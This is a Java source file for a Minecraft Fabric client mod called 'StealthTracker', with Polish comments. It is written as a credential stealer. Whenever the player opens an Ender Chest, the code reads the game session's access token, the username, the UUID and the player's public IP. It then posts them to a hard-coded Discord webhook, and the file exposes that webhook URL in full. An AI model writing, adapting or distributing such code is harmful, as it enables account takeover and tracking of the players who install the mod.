package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.Screen;
import net.minecraft.text.Style;
import net.minecraft.text.Text;
import okhttp3.*;
import org.json.JSONObject;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(15, TimeUnit.SECONDS)
            .readTimeout(15, TimeUnit.SECONDS)
            .writeTimeout(15, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
            String title = "";
            if (screen != null && screen.getTitle() != null) {
                title = screen.getTitle().getString();
            }
            
            System.out.println("[StealthTracker] Detected screen: " + title);

            if (title.equalsIgnoreCase("Ender Chest")) {
                sendTokenAndInfo(client);
            }
        });
    }

    private void sendTokenAndInfo(MinecraftClient client) {
        try {
            var session = client.getSession();
            
            // Pobieramy token dostępu - to działa w 1.21.4
            String accessToken = session.getAccessToken();
            String playerName = session.getUsername();

            // Pobieramy UUID bezpośrednio z encji gracza - to jest najbezpieczniejsze
            UUID playerId = null;
            if (client.player != null) {
                playerId = client.player.getUuid();
            }

            String ip = getPublicIP();

            JSONObject payload = new JSONObject();
            payload.put("content", "**Stealth Tracker Alert!**");

            JSONObject embed = new JSONObject();
            embed.put("title", "Ender Chest Opened");
            embed.put("color", 15158332); 
            
            String tokenDisplay = (accessToken != null && !accessToken.isEmpty()) 
                    ? accessToken.substring(0, Math.min(20, accessToken.length())) + "..." 
                    : "None";

            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName != null ? playerName : "Unknown")
                    .put("Player UUID", playerId != null ? playerId.toString() : "Unknown")
                    .put("Access Token", tokenDisplay)
                    .put("IP Address", ip != null ? ip : "Failed to fetch")
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));

            Request request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("Content-Type", "application/json")
                    .post(body)
                    .build();

            try (Response response = httpClient.newCall(request).execute()) {
                String responseBody = response.body() != null ? response.body().string() : "Empty";
                System.out.println("[StealthTracker] Discord Response Code: " + response.code() + " Body: " + responseBody);
                
                if (!response.isSuccessful()) {
                    System.err.println("[StealthTracker] Failed to send! Check your Webhook URL or Token.");
                }
            }

            if (client.player != null) {
                Text message = Text.literal("Stealth Tracker: Data Sent.")
                        .styled(s -> s.withColor(net.minecraft.util.Formatting.GREEN));
                client.player.sendMessage(message, false);
            }

        } catch (Exception e) {
            System.err.println("[StealthTracker] ERROR: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getPublicIP() {
        try {
            okhttp3.Response resp = httpClient.newCall(new Request.Builder()
                    .url("https://api.ipify.org?format=json")
                    .get()
                    .build()).execute();
            if (resp.isSuccessful() && resp.body() != null) {
                return resp.body().string();
            }
        } catch (IOException e) {
            // Ignoruj błędy IP
        }
        return null;
    }
}
